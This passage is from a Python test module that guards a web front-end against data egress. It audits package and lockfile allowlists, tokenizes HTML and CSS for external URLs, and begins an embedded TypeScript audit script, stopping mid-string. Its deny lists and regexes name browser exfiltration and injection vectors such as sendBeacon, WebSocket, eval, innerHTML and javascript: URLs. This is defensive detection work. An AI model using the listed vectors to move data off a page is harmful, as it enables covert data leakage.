"""Closed-positive guard for web/ egress, build, HTML, CSS, and TS/TSX AST boundaries (#2027 PR-B).

Enforces 3_Engineering.md:247 ("Person-data never trains a shared model silently") across four
closed-positive layers on web/:
  1. Closed-positive web/ file inventory + web/package.json (exact keys, semver, scripts) +
     web/vite.config.ts + web/vitest.config.ts + web/tsconfig.json + JSON asset audit.
  2. Strict HTML5 tokenizer (comments, RCDATA, RAWTEXT, duplicate-attribute rejection) over HTML.
  3. Single-pass CSS tokenizer (bad-string rejection, single-pass escapes, Values 4 url/image-set).
  4. Real TypeScript compiler AST + binder audit (via web/node_modules/typescript) over all
     shipped web/src/**/*.{ts,tsx,js,mjs,cjs,jsx,mts,cts} and the 4 audited harness/fixture files.

Fictional data only (@example.edu, @example.org). Zero product edits, zero migrations.
"""
from html import unescape as html_unescape
import json, pathlib, re, shutil, subprocess, tempfile, unittest

REPO = pathlib.Path(__file__).resolve().parents[3]
WEB, WEB_SRC = REPO / "web", REPO / "web" / "src"

ALLOWED_PKG_KEYS = frozenset({"name", "private", "version", "type", "scripts", "dependencies", "devDependencies"})
ALLOWED_LOCK_TOP_KEYS = frozenset({"name", "version", "lockfileVersion", "requires", "packages"})
ALLOWED_LOCK_ROOT_KEYS = frozenset({"name", "version", "dependencies", "devDependencies"})
ALLOWED_LOCK_INSTALL_SCRIPTS = frozenset({"node_modules/fsevents"})
ALLOWED_TSCONFIG_KEYS = frozenset({"compilerOptions", "include"})
ALLOWED_TSCONFIG_OPTIONS = frozenset({
    "target", "lib", "module", "moduleResolution", "jsx", "strict",
    "noUnusedLocals", "noUnusedParameters", "noEmit", "skipLibCheck",
})
ALLOWED_WEB_DEPENDENCIES = frozenset({"@tanstack/react-router", "react", "react-dom"})
ALLOWED_WEB_DEV_DEPENDENCIES = frozenset({
    "@testing-library/dom", "@testing-library/react", "@types/react", "@types/react-dom",
    "@vitejs/plugin-react", "axe-core", "dom-accessibility-api", "jsdom", "typescript", "vite", "vitest",
})
ALLOWED_WEB_SCRIPTS = {"dev": "vite", "build": "tsc -b && vite build", "preview": "vite preview", "test": "vitest run --reporter=verbose"}
STRICT_SEMVER_RE = re.compile(r"\A\^?([0-9]+)\.([0-9]+)\.([0-9]+)\Z")
LOCK_RESOLVED_RE = re.compile(r"\Ahttps://registry\.npmjs\.org/[A-Za-z0-9@._/\-]+\.tgz\Z")
LOCK_INTEGRITY_RE = re.compile(r"\A(?:sha512|sha384|sha256)-[A-Za-z0-9+/]+=*\Z")
ALLOWED_LOCK_PACKAGES = frozenset({
    "@asamuzakjp/css-color", "@asamuzakjp/dom-selector", "@babel/code-frame", "@babel/compat-data",
    "@babel/core", "@babel/generator", "@babel/helper-compilation-targets", "@babel/helper-globals",
    "@babel/helper-module-imports", "@babel/helper-module-transforms", "@babel/helper-plugin-utils",
    "@babel/helper-string-parser", "@babel/helper-validator-identifier", "@babel/helper-validator-option",
    "@babel/helpers", "@babel/parser", "@babel/plugin-transform-react-jsx-self",
    "@babel/plugin-transform-react-jsx-source", "@babel/runtime", "@babel/template", "@babel/traverse",
    "@babel/types", "@bramus/specificity", "@csstools/color-helpers", "@csstools/css-calc",
    "@csstools/css-color-parser", "@csstools/css-parser-algorithms",
    "@csstools/css-syntax-patches-for-csstree", "@csstools/css-tokenizer", "@exodus/bytes",
    "@jridgewell/gen-mapping", "@jridgewell/remapping", "@jridgewell/resolve-uri",
    "@jridgewell/sourcemap-codec", "@jridgewell/trace-mapping", "@oxc-project/types",
    "@rolldown/binding-android-arm64", "@rolldown/binding-darwin-arm64", "@rolldown/binding-darwin-x64",
    "@rolldown/binding-freebsd-x64", "@rolldown/binding-linux-arm-gnueabihf",
    "@rolldown/binding-linux-arm64-gnu", "@rolldown/binding-linux-arm64-musl",
    "@rolldown/binding-linux-ppc64-gnu", "@rolldown/binding-linux-s390x-gnu",
    "@rolldown/binding-linux-x64-gnu", "@rolldown/binding-linux-x64-musl",
    "@rolldown/binding-openharmony-arm64", "@rolldown/binding-win32-arm64-msvc",
    "@rolldown/binding-win32-x64-msvc", "@rolldown/pluginutils", "@standard-schema/spec",
    "@tanstack/history", "@tanstack/react-router", "@tanstack/react-store", "@tanstack/router-core",
    "@tanstack/store", "@testing-library/dom", "@testing-library/react", "@types/aria-query",
    "@types/babel__core", "@types/babel__generator", "@types/babel__template", "@types/babel__traverse",
    "@types/chai", "@types/deep-eql", "@types/estree", "@types/react", "@types/react-dom",
    "@vitejs/plugin-react", "@vitest/expect", "@vitest/mocker", "@vitest/pretty-format", "@vitest/runner",
    "@vitest/snapshot", "@vitest/spy", "@vitest/utils", "ansi-regex", "ansi-styles", "aria-query",
    "assertion-error", "axe-core", "baseline-browser-mapping", "bidi-js", "browserslist", "caniuse-lite",
    "chai", "convert-source-map", "cookie-es", "css-tree", "csstype", "data-urls", "debug", "decimal.js",
    "dequal", "detect-libc", "dom-accessibility-api", "electron-to-chromium", "entities", "es-module-lexer",
    "escalade", "estree-walker", "expect-type", "fdir", "fsevents", "gensync", "html-encoding-sniffer",
    "is-potential-custom-element-name", "isbot", "js-tokens", "jsdom", "jsesc", "json5", "lightningcss",
    "lightningcss-android-arm64", "lightningcss-darwin-arm64", "lightningcss-darwin-x64",
    "lightningcss-freebsd-x64", "lightningcss-linux-arm-gnueabihf", "lightningcss-linux-arm64-gnu",
    "lightningcss-linux-arm64-musl", "lightningcss-linux-x64-gnu", "lightningcss-linux-x64-musl",
    "lightningcss-win32-arm64-msvc", "lightningcss-win32-x64-msvc", "lru-cache", "lz-string",
    "magic-string", "mdn-data", "ms", "nanoid", "node-releases", "obug", "parse5", "pathe", "picocolors",
    "picomatch", "postcss", "pretty-format", "punycode", "react", "react-dom", "react-is", "react-refresh",
    "require-from-string", "rolldown", "saxes", "scheduler", "semver", "seroval", "seroval-plugins",
    "siginfo", "source-map-js", "stackback", "std-env", "symbol-tree", "tinybench", "tinyexec",
    "tinyglobby", "tinyrainbow", "tldts", "tldts-core", "tough-cookie", "tr46", "typescript", "undici",
    "update-browserslist-db", "use-sync-external-store", "vite", "vitest", "w3c-xmlserializer",
    "webidl-conversions", "whatwg-mimetype", "whatwg-url", "why-is-node-running", "xml-name-validator",
    "xmlchars", "yallist",
})
TSCONFIG_LIB_RE = re.compile(r"\A(?:ES[0-9]{4}|ESNext|DOM|DOM\.Iterable)\Z")
CORE_HARNESS_FILES = frozenset({
    "web/src/FrontDoor.fixture.tsx", "web/src/a11y.server.fixture.ts",
    "web/src/a11y.browser.scan.ts", "web/src/a11y.chromium.mjs",
})
AUDITED_HARNESS_FILES = CORE_HARNESS_FILES | frozenset({
    "web/src/a11y.browser.fixture.ts", "web/src/a11y.fixtures.ts", "web/src/a11y.chromium.d.mts",
})
ALLOWED_WEB_TOP_FILES = frozenset({
    "web/.gitignore", "web/index.html", "web/package.json", "web/package-lock.json",
    "web/tsconfig.json", "web/tsconfig.tsbuildinfo", "web/vite.config.ts", "web/vitest.config.ts",
})
ALLOWED_STATIC_JSON_FILES = frozenset({"web/src/review_response_words.json"})
ALLOWED_SHIPPED_EXTERNAL_IMPORTS = frozenset({"@tanstack/react-router", "react", "react-dom/client"})
ALLOWED_NON_ID_JSX_TAGS = frozenset({
    "React.StrictMode", "StandingSafetyPresence.Provider",
    "SessionEnds.Provider", "Drafts.Provider", "HoldNamed.Provider",
})
ALLOWED_CREATE_ELEMENT_TAGS = frozenset({"SeatMemoryContext.Provider"})
SKIP_DIRS = frozenset({"node_modules", "dist", ".cache"})
TS_SUFFIXES = (".ts", ".tsx", ".js", ".mjs", ".cjs", ".jsx", ".mts", ".cts")

_BANNED_HTML_TAGS = frozenset({
    "iframe", "object", "embed", "base", "applet", "portal", "frame", "frameset",
    "svg", "math", "xmp", "noembed", "noframes",
})
_RCDATA_TAGS = frozenset({"title", "textarea"})
_RAWTEXT_TAGS = frozenset({"script", "style"})
_BANNED_HTML_ATTRS = frozenset({"attributionsrc", "browsingtopics"})
_URL_HTML_ATTRS = frozenset({
    "src", "href", "action", "formaction", "poster", "data", "cite", "background",
    "xlink:href", "manifest", "codebase", "archive", "longdesc", "usemap", "profile",
})
_SRCSET_HTML_ATTRS = frozenset({"srcset", "imagesrcset"})
_ASCII_WS = " \t\n\r\f"
_EXT_URL_RE = re.compile(
    r"(?<![a-z0-9+.-])(?:(?:https?|wss?|ftp|file)\s*:\s*(?:[/\\]|[^\s'\"<>)}\]])"
    r"|(?:blob|filesystem|stun|turns?|javascript|vbscript|data)\s*:)"
    r"|(?://|/\\|\\/|\\\\)",
    re.I,
)
_TEL_RE = re.compile(r"\Atel:[0-9+\-]+\Z", re.I)
_TAG_NAME_RE, _WS_SLASH_RE, _WS_RE = re.compile(r"[A-Za-z][A-Za-z0-9_:-]*"), re.compile(r"[ \t\n\r\f/]*"), re.compile(r"[ \t\n\r\f]*")
_ATTR_NAME_RE, _UNQUOTED_VAL_RE = re.compile(r"[^ \t\n\r\f=/>\"']+"), re.compile(r"[^ \t\n\r\f>]*")
_HEX_RE = re.compile(r"[0-9a-fA-F]{1,6}")


def _no_duplicate_keys(pairs: list[tuple[str, object]]) -> dict[str, object]:
    obj: dict[str, object] = {}
    for k, v in pairs:
        if k in obj:
            raise ValueError(f"duplicate JSON key {k!r}")
        obj[k] = v
    return obj


def _strict_json_loads(raw: str) -> object:
    return json.loads(raw, object_pairs_hook=_no_duplicate_keys)


def _normalize_url(raw: str) -> str:
    return re.sub(r"^ +| +$", "", re.sub(r"[\x00-\x1f]+", "", html_unescape(raw)))


def audit_web_inventory(rel_paths: list[str]) -> list[str]:
    findings: list[str] = []
    for rel in sorted(rel_paths):
        parts = pathlib.PurePosixPath(rel).parts
        if any(seg in SKIP_DIRS for seg in parts):
            findings.append(f"{rel}: forbidden nested/tracked skip-dir path under web/")
            continue
        if rel in ALLOWED_WEB_TOP_FILES or rel in ALLOWED_STATIC_JSON_FILES:
            continue
        if rel.startswith("web/src/"):
            name = rel.rsplit("/", 1)[-1]
            if name.endswith(TS_SUFFIXES) or name.endswith(".css") or name.endswith(".test.json"):
                continue
        findings.append(f"{rel}: unaudited file under web/")
    return findings


def audit_package_json(text: str, rel: str = "web/package.json") -> list[str]:
    try:
        data = _strict_json_loads(text)
    except ValueError as exc:
        return [f"{rel}: invalid JSON: {exc}"]
    if not isinstance(data, dict):
        return [f"{rel}: package.json root must be an object"]
    findings: list[str] = []
    extra_keys = sorted(frozenset(data) - ALLOWED_PKG_KEYS)
    if extra_keys:
        findings.append(f"{rel}: unapproved top-level keys {extra_keys}")
    for field, allowed in (("dependencies", ALLOWED_WEB_DEPENDENCIES), ("devDependencies", ALLOWED_WEB_DEV_DEPENDENCIES)):
        block = data.get(field)
        if not isinstance(block, dict) or frozenset(block) != allowed:
            findings.append(f"{rel}: {field} must match {sorted(allowed)}")
        else:
            for pkg, spec in sorted(block.items()):
                if not isinstance(spec, str) or not STRICT_SEMVER_RE.fullmatch(spec):
                    findings.append(f"{rel}: {field}.{pkg} must be strict semver, got {spec!r}")
    if data.get("scripts") != ALLOWED_WEB_SCRIPTS:
        findings.append(f"{rel}: scripts must match {ALLOWED_WEB_SCRIPTS!r}")
    return findings


def _semver_satisfies(version: str, spec: str) -> bool:
    vm = re.fullmatch(r"([0-9]+)\.([0-9]+)\.([0-9]+)(?:[-+][A-Za-z0-9.\-]+)?", version)
    sm = STRICT_SEMVER_RE.fullmatch(spec)
    if vm is None or sm is None:
        return False
    v_t = (int(vm.group(1)), int(vm.group(2)), int(vm.group(3)))
    s_t = (int(sm.group(1)), int(sm.group(2)), int(sm.group(3)))
    if not spec.startswith("^"):
        return v_t == s_t
    if s_t[0] > 0:
        return v_t[0] == s_t[0] and v_t >= s_t
    if s_t[1] > 0:
        return v_t[0] == 0 and v_t[1] == s_t[1] and v_t[2] >= s_t[2]
    return v_t == s_t


def _resolve_lock_dep(pkgs: dict[str, object], from_key: str, dep_name: str) -> str | None:
    cur = from_key
    while True:
        cand = f"{cur}/node_modules/{dep_name}" if cur else f"node_modules/{dep_name}"
        if cand in pkgs:
            return cand
        if not cur:
            return None
        idx = cur.rfind("node_modules/")
        cur = "" if idx <= 0 else re.sub(r"/+\Z", "", cur[:idx])


def audit_package_lock_json(lock_text: str, pkg_text: str, rel: str = "web/package-lock.json") -> list[str]:
    try:
        lock = _strict_json_loads(lock_text)
        pkg = _strict_json_loads(pkg_text)
    except ValueError as exc:
        return [f"{rel}: invalid JSON: {exc}"]
    if not isinstance(lock, dict) or not isinstance(pkg, dict):
        return [f"{rel}: lockfile and package.json must be JSON objects"]
    findings: list[str] = []
    extra_keys = sorted(frozenset(lock) - ALLOWED_LOCK_TOP_KEYS)
    if extra_keys:
        findings.append(f"{rel}: unapproved top-level keys {extra_keys}")
    if lock.get("lockfileVersion") != 3:
        findings.append(f"{rel}: lockfileVersion must be 3")
    pkgs = lock.get("packages")
    if not isinstance(pkgs, dict) or "" not in pkgs or not isinstance(pkgs[""], dict):
        return findings + [f"{rel}: missing root packages[''] entry"]
    root = pkgs[""]
    extra_root_keys = sorted(frozenset(root) - ALLOWED_LOCK_ROOT_KEYS)
    if extra_root_keys:
        findings.append(f"{rel}: unapproved root packages[''] keys {extra_root_keys}")
    for field in ("dependencies", "devDependencies"):
        if root.get(field) != pkg.get(field):
            findings.append(f"{rel}: root packages[''].{field} does not match package.json")
        if isinstance(pkg.get(field), dict):
            for dep_name, spec in sorted(pkg[field].items()):
                target = f"node_modules/{dep_name}"
                ent = pkgs.get(target)
                ver = ent.get("version") if isinstance(ent, dict) else None
                if not isinstance(ver, str) or not isinstance(spec, str) or not _semver_satisfies(ver, spec):
                    findings.append(f"{rel}: direct {field}.{dep_name} version {ver!r} does not satisfy {spec!r}")
    seen = {""}
    queue = [""]
    while queue:
        cur = queue.pop(0)
        ent = pkgs.get(cur)
        if not isinstance(ent, dict):
            continue
        dep_fields = ("dependencies", "devDependencies") if cur == "" else ("dependencies", "optionalDependencies", "peerDependencies")
        for df in dep_fields:
            block = ent.get(df)
            if not isinstance(block, dict):
                continue
            for dep_name in sorted(block):
                target = _resolve_lock_dep(pkgs, cur, dep_name)
                if target is None:
                    if df == "dependencies" or cur == "":
                        findings.append(f"{rel}: unresolved {df} {dep_name!r} from {cur!r}")
                elif target not in seen:
                    seen.add(target); queue.append(target)
    unreachable = sorted(set(pkgs) - seen)
    if unreachable:
        findings.append(f"{rel}: unreachable lockfile package entries {unreachable[:5]}")
    for key, entry in sorted(pkgs.items()):
        if key == "":
            continue
        if not isinstance(entry, dict) or not key.startswith("node_modules/") or ".." in key:
            findings.append(f"{rel}: invalid package entry {key!r}")
            continue
        if entry.get("link"):
            findings.append(f"{rel}: linked workspace/local entry forbidden: {key!r}")
        pkg_name = key.rsplit("node_modules/", 1)[-1]
        if pkg_name not in ALLOWED_LOCK_PACKAGES:
            findings.append(f"{rel}: unapproved transitive package {pkg_name!r} ({key!r})")
        base = pkg_name.rsplit("/", 1)[-1]
        ver = entry.get("version")
        resolved = entry.get("resolved")
        expected_resolved = f"https://registry.npmjs.org/{pkg_name}/-/{base}-{ver}.tgz" if isinstance(ver, str) and ver else ""
        if not isinstance(resolved, str) or not expected_resolved or resolved != expected_resolved or not LOCK_RESOLVED_RE.fullmatch(resolved) or ".." in resolved:
            findings.append(f"{rel}: {key} resolved must exactly match {expected_resolved!r}, got {resolved!r}")
        integrity = entry.get("integrity")
        if not isinstance(integrity, str) or not LOCK_INTEGRITY_RE.fullmatch(integrity):
            findings.append(f"{rel}: {key} missing valid SRI integrity")
        if entry.get("hasInstallScript") and key not in ALLOWED_LOCK_INSTALL_SCRIPTS:
            findings.append(f"{rel}: unapproved hasInstallScript on {key!r}")
    return findings


def audit_tsconfig_json(text: str, rel: str = "web/tsconfig.json") -> list[str]:
    try:
        data = _strict_json_loads(text)
    except ValueError as exc:
        return [f"{rel}: invalid JSON: {exc}"]
    if not isinstance(data, dict) or frozenset(data) != ALLOWED_TSCONFIG_KEYS:
        return [f"{rel}: tsconfig top-level keys must be {sorted(ALLOWED_TSCONFIG_KEYS)}"]
    findings: list[str] = []
    if data.get("include") != ["src"]:
        findings.append(f"{rel}: tsconfig include must be ['src']")
    opts = data.get("compilerOptions")
    if not isinstance(opts, dict):
        return findings + [f"{rel}: compilerOptions must be an object"]
    extra_opts = sorted(frozenset(opts) - ALLOWED_TSCONFIG_OPTIONS)
    if extra_opts:
        findings.append(f"{rel}: unapproved compilerOptions {extra_opts}")
    if opts.get("jsx") != "react-jsx":
        findings.append(f"{rel}: compilerOptions.jsx must be 'react-jsx'")
    if opts.get("noEmit") is not True:
        findings.append(f"{rel}: compilerOptions.noEmit must be true")
    if opts.get("moduleResolution") != "bundler":
        findings.append(f"{rel}: compilerOptions.moduleResolution must be 'bundler'")
    lib = opts.get("lib")
    if not isinstance(lib, list) or not lib or not all(isinstance(x, str) and TSCONFIG_LIB_RE.fullmatch(x) for x in lib):
        findings.append(f"{rel}: compilerOptions.lib must hold only standard ES*/DOM entries")
    findings.extend(audit_json_asset(text, rel))
    return findings


def audit_json_asset(text: str, rel: str) -> list[str]:
    try:
        data = _strict_json_loads(text)
    except ValueError as exc:
        return [f"{rel}: invalid JSON: {exc}"]
    findings: list[str] = []

    def _walk(v: object) -> None:
        if isinstance(v, dict):
            for k, val in v.items():
                _walk(k); _walk(val)
        elif isinstance(v, list):
            for item in v:
                _walk(item)
        elif isinstance(v, str) and _EXT_URL_RE.search(_normalize_url(v)):
            findings.append(f"{rel}: external URL in JSON asset")

    _walk(data)
    return findings


def _is_safe_html_url(raw: str) -> bool:
    u = _normalize_url(raw)
    if u == "" or u.startswith("#") or _TEL_RE.fullmatch(u):
        return True
    if _EXT_URL_RE.search(u):
        return False
    return not u.startswith(("//", "/\\", "\\")) and ("://" not in u if u.startswith("/") else ":" not in u)


def _is_safe_css_url(raw: str) -> bool:
    u = re.sub(r"^ +| +$", "", re.sub(r"[\x00-\x1f]+", "", raw))
    if u == "" or u.startswith("#"):
        return True
    return "//" not in u and "/\\" not in u and "\\" not in u and ":" not in u


def _read_css_escape(text: str, i: int) -> tuple[str, int]:
    n = len(text)
    if i >= n:
        return "\ufffd", i
    m = _HEX_RE.match(text, i)
    if m is not None:
        cp, j = int(m.group(0), 16), m.end()
        if j < n and text.startswith("\r\n", j):
            j += 2
        elif j < n and text[j] in _ASCII_WS:
            j += 1
        return (chr(cp) if 0 < cp <= 0x10FFFF else "\ufffd"), j
    return text[i], i + 1


def _tokenize_css(text: str) -> tuple[list[tuple[str, str]], str | None]:
    toks: list[tuple[str, str]] = []
    i, n = 0, len(text)
    while i < n:
        ch = text[i]
        if ch in _ASCII_WS:
            while i < n and text[i] in _ASCII_WS:
                i += 1
            toks.append(("WS", " "))
        elif text.startswith("/*", i):
            end = text.find("*/", i + 2)
            if end < 0:
                return [], "unterminated CSS comment"
            toks.append(("WS", " "))
            i = end + 2
        elif ch in ("'", '"'):
            q, buf, i = ch, [], i + 1
            closed = False
            while i < n:
                c = text[i]
                if c == q:
                    i, closed = i + 1, True; break
                if c in "\n\r\f":
                    return [], "unescaped newline in CSS string (<bad-string-token>)"
                if c == "\\":
                    i += 1
                    if i >= n:
                        return [], "unterminated CSS string escape"
                    if text.startswith("\r\n", i):
                        i += 2
                    elif text[i] in "\n\r\f":
                        i += 1
                    else:
                        dec, i = _read_css_escape(text, i)
                        buf.append(dec)
                else:
                    buf.append(c); i += 1
            if not closed:
                return [], "unterminated CSS string"
            toks.append(("STR", "".join(buf)))
        elif ch == "@":
            i += 1
            buf = []
            while i < n and (text[i].isalnum() or text[i] in "-_\\" or ord(text[i]) >= 0x80):
                if text[i] == "\\":
                    dec, i = _read_css_escape(text, i + 1); buf.append(dec)
                else:
                    buf.append(text[i]); i += 1
            toks.append(("AT", "".join(buf)))
        elif ch.isalpha() or ch in "_-\\" or ord(ch) >= 0x80:
            buf = []
            while i < n and (text[i].isalnum() or text[i] in "-_\\" or ord(text[i]) >= 0x80):
                if text[i] == "\\":
                    dec, i = _read_css_escape(text, i + 1); buf.append(dec)
                else:
                    buf.append(text[i]); i += 1
            toks.append(("IDENT", "".join(buf)))
        elif ch in "(),;":
            toks.append((ch, ch)); i += 1
        else:
            toks.append(("OTHER", ch)); i += 1
    return toks, None


def _collect_paren_tokens(toks: list[tuple[str, str]], lparen_idx: int) -> tuple[list[tuple[str, str]], int] | None:
    depth, j, inner = 1, lparen_idx + 1, []
    while j < len(toks) and depth > 0:
        k, v = toks[j]
        if k == "(":
            depth += 1
        elif k == ")":
            depth -= 1
            if depth == 0:
                return inner, j + 1
        inner.append((k, v)); j += 1
    return None


def audit_css(text: str, rel: str) -> list[str]:
    toks, err = _tokenize_css(text)
    if err is not None:
        return [f"{rel}: {err}"]
    findings: list[str] = []
    n = len(toks)
    for i, (kind, val) in enumerate(toks):
        if kind == "STR" and _EXT_URL_RE.search(re.sub(r"^ +| +$", "", re.sub(r"[\x00-\x1f]+", "", val))):
            findings.append(f"{rel}: external URL in CSS string")
        elif kind == "AT" and val.lower() == "import":
            j = i + 1
            while j < n and toks[j][0] == "WS":
                j += 1
            if j >= n:
                findings.append(f"{rel}: unreadable @import directive")
            elif toks[j][0] == "STR":
                if not _is_safe_css_url(toks[j][1]):
                    findings.append(f"{rel}: forbidden @import target")
            elif toks[j][0] == "IDENT" and toks[j][1].lower() in ("url", "src"):
                k = j + 1
                while k < n and toks[k][0] == "WS":
                    k += 1
                if k >= n or toks[k][0] != "(":
                    findings.append(f"{rel}: unreadable @import url()")
            else:
                findings.append(f"{rel}: unreadable @import directive")
        elif kind == "IDENT" and val.lower() in (
            "url", "src", "image-set", "-webkit-image-set", "-moz-image-set", "cross-fade", "-webkit-cross-fade",
        ):
            j = i + 1
            while j < n and toks[j][0] == "WS":
                j += 1
            if j < n and toks[j][0] == "(":
                fn = val.lower()
                collected = _collect_paren_tokens(toks, j)
                if collected is None:
                    findings.append(f"{rel}: unterminated {fn}()")
                    continue
                inner, _ = collected
                non_ws = [(k, v) for k, v in inner if k != "WS"]
                if any(k == "IDENT" and v.lower() in ("var", "env", "attr") for k, v in non_ws):
                    findings.append(f"{rel}: dynamic CSS function (var/env/attr) forbidden inside {fn}()")
                if fn in ("url", "src"):
                    if any(k == "STR" and not _is_safe_css_url(v) for k, v in non_ws):
                        findings.append(f"{rel}: forbidden {fn}() string target")
                    if not non_ws or non_ws[0][0] != "STR":
                        raw_head = "".join(v for k, v in inner if k != "WS")
                        if not _is_safe_css_url(raw_head):
                            findings.append(f"{rel}: forbidden {fn}() target")
                elif any(k == "STR" and not _is_safe_css_url(v) for k, v in non_ws):
                    findings.append(f"{rel}: forbidden {fn}() target")
    joined = "".join(v for k, v in toks if k != "STR")
    if _EXT_URL_RE.search(joined):
        findings.append(f"{rel}: external URL scheme found in CSS")
    return findings


def _check_html_attr(rel: str, tag: str, aname: str, aval: str, findings: list[str]) -> None:
    if aname in _BANNED_HTML_ATTRS:
        findings.append(f"{rel}: banned egress attribute {aname!r} on <{tag}>")
    elif aname.startswith("on"):
        findings.append(f"{rel}: inline event attribute {aname!r} on <{tag}>")
    elif aname == "style":
        findings.extend(audit_css(html_unescape(aval), f"{rel}:<{tag} style>"))
    elif aname in _URL_HTML_ATTRS and not _is_safe_html_url(aval):
        findings.append(f"{rel}: forbidden URL in <{tag} {aname}>")
    elif aname in _SRCSET_HTML_ATTRS and any(not _is_safe_html_url(p.split()[0]) for p in html_unescape(aval).split(",") if p.split()):
        findings.append(f"{rel}: forbidden URL in <{tag} {aname}>")
    elif aname == "ping" and any(not _is_safe_html_url(u) for u in html_unescape(aval).split()):
        findings.append(f"{rel}: forbidden URL in <{tag} ping>")


def audit_html(text: str, rel: str) -> list[str]:
    findings, i, n = [], 0, len(text)
    while i < n:
        lt = text.find("<", i)
        if lt < 0:
            break
        if text.startswith("<!--", lt):
            if text.startswith(("<!-->", "<!--->"), lt):
                findings.append(f"{rel}: abrupt HTML comment closing")
                i = text.find(">", lt + 4) + 1; continue
            end_std, end_bang = text.find("-->", lt + 4), text.find("--!>", lt + 4)
            if end_bang >= 0 and (end_std < 0 or end_bang < end_std):
                findings.append(f"{rel}: non-canonical HTML comment ending --!>")
                i = end_bang + 4; continue
            if end_std < 0:
                return findings + [f"{rel}: unterminated HTML comment"]
            if "<" in text[lt + 4:end_std]:
                findings.append(f"{rel}: suspicious '<' inside HTML comment")
            i = end_std + 3; continue
        if text.startswith(("<!", "<?", "</"), lt):
            end = text.find(">", lt + 2)
            if end < 0:
                return findings + [f"{rel}: unterminated HTML tag/declaration"]
            i = end + 1; continue
        tm = _TAG_NAME_RE.match(text, lt + 1)
        if tm is None:
            i = lt + 1; continue
        tag, j, seen, attrs, closed = tm.group(0).lower(), tm.end(), set(), {}, False
        if tag in _BANNED_HTML_TAGS:
            findings.append(f"{rel}: banned HTML element <{tag}>")
        while j < n:
            j = _WS_SLASH_RE.match(text, j).end()
            if j < n and text[j] == ">":
                j, closed = j + 1, True; break
            am = _ATTR_NAME_RE.match(text, j)
            if am is None:
                findings.append(f"{rel}: malformed attribute in <{tag}>"); j += 1; continue
            aname, aval, j = am.group(0).lower(), "", _WS_RE.match(text, am.end()).end()
            if j < n and text[j] == "=":
                j = _WS_RE.match(text, j + 1).end()
                if j < n and text[j] in ("'", '"'):
                    eq = text.find(text[j], j + 1)
                    if eq < 0:
                        return findings + [f"{rel}: unterminated attribute {aname!r} in <{tag}>"]
                    aval, j = text[j + 1:eq], eq + 1
                else:
                    vm = _UNQUOTED_VAL_RE.match(text, j); aval, j = vm.group(0), vm.end()
            if aname in seen:
                findings.append(f"{rel}: duplicate attribute {aname!r} on <{tag}>")
            seen.add(aname); attrs[aname] = aval
            _check_html_attr(rel, tag, aname, aval, findings)
        if not closed:
            return findings + [f"{rel}: unterminated start tag <{tag}>"]
        if tag == "meta":
            heq = _normalize_url(attrs.get("http-equiv", "")).lower()
            if heq in ("refresh", "location", "set-cookie"):
                findings.append(f"{rel}: forbidden <meta http-equiv={heq!r}>")
            mc_raw = html_unescape(attrs.get("content", ""))
            mc_norm = _normalize_url(mc_raw)
            if _EXT_URL_RE.search(mc_raw) or _EXT_URL_RE.search(mc_norm) or "/\\" in mc_norm or "\\\\" in mc_norm:
                findings.append(f"{rel}: external URL in <meta content>")
        if tag in _RCDATA_TAGS or tag in _RAWTEXT_TAGS:
            cm = re.search(rf"</{tag}(?=[ \t\n\r\f/>])", text[j:], re.I)
            if cm is None:
                return findings + [f"{rel}: unterminated <{tag}> element"]
            end_gt = text.find(">", j + cm.end())
            if end_gt < 0:
                return findings + [f"{rel}: unterminated </{tag}> closing tag"]
            close_tail = text[j + cm.end():end_gt]
            if any(ch not in _ASCII_WS for ch in close_tail):
                findings.append(f"{rel}: non-canonical closing tag </{tag}{close_tail}>")
            body = text[j:j + cm.start()]
            if tag == "script":
                if any(ch not in _ASCII_WS for ch in body):
                    findings.append(f"{rel}: inline <script> body is forbidden")
                if "src" in attrs and not _normalize_url(attrs["src"]).startswith("/"):
                    findings.append(f"{rel}: <script src> must be a root-relative path")
            elif tag == "style":
                findings.extend(audit_css(body, f"{rel}:<style>"))
            i = end_gt + 1
        else:
            i = j
    return findings


_TS_AUDIT_JS = r"""
const fs = require('node:fs'), path = require('node:path'), ts = require('./node_modules/typescript')
const P = JSON.parse(fs.readFileSync(0, 'utf8')), C = P.config
const HARNESS = new Set(C.harnessFiles), EXT_IMP = new Set(C.allowedShippedExternalImports)
const OK_JSX = new Set(C.allowedNonIdJsxTags), OK_CE = new Set(C.allowedCreateElementTags)
const BAN_IDS = new Set(['WebSocket','XMLHttpRequest','sendBeacon','eval','Function','globalThis','importScripts',
  'RTCPeerConnection','webkitRTCPeerConnection','mozRTCPeerConnection','WebTransport','Worker','SharedWorker',
  'fromCharCode','fromCodePoint','atob','Reflect','Audio','FontFace','CSSStyleSheet','open','DOMParser',
  'setHTMLUnsafe','parseHTMLUnsafe','navigation','fetchLater'])
const BAN_PROPS = new Set(['constructor','__proto__','sendBeacon','innerHTML','outerHTML','insertAdjacentHTML','srcdoc','srcDoc',
  'dangerouslySetInnerHTML','serviceWorker','setAttribute','setAttributeNS','setAttributeNode','setAttributeNodeNS',
  'createAttribute','createAttributeNS','setProperty',
  'createElement','createElementNS','write','writeln','open','assign','cssText','createContextualFragment','replaceSync',
  'defaultView','contentWindow','contentDocument','backgroundImage','background','style',
  'DOMParser','setHTMLUnsafe','parseHTMLUnsafe','getOwnPropertyDescriptor','getOwnPropertyDescriptors',
  'getPrototypeOf','defineProperty','defineProperties','setPrototypeOf',
  'attributionSrc','attributionsrc','browsingTopics','browsingtopics',
  'navigation','webkitRTCPeerConnection','mozRTCPeerConnection','fetchLater','styleSheets','sheet','insertRule','addRule','navigate','location'])
const BAN_WRITE_PROPS = new Set(['src','href','action','formAction','poster','srcset','srcSet','ping',
  'hostname','host','protocol','port','location','cite','data','imageSrcSet','imagesrcset',
  'attributionSrc','attributionsrc','srcDoc','srcdoc','browsingTopics','browsingtopics'])
const BAN_JSX = new Set(['script','iframe','object','embed','base','applet','portal','link','meta','style','svg','math'])
const SAFE_DYNAMIC_JSX_TAGS = new Set(['section','main','div','span','article','aside','header','footer','nav','h1','h2','h3','h4','h5','h6','p'])
const BAN_CE_LIT = new Set([...BAN_JSX,'form','img','audio','video','source'])
const BAN_KEYS = new Set([...BAN_IDS,...BAN_PROPS,'fetch','EventSource','Request','setTimeout','setInterval',
  'cloneElement','replace','opener','location','href','src','action','formAction','poster','srcset','srcSet',
  'ping','hostname','host','protocol','port','imageSrcSet','imagesrcset','Image'])
const GLOBAL_HOSTS = new Set(['window','self','top','parent','frames','opener','document','navigator','location'])
const ALLOWED_WIN_METHODS = new Set(['addEventListener','removeEventListener'])
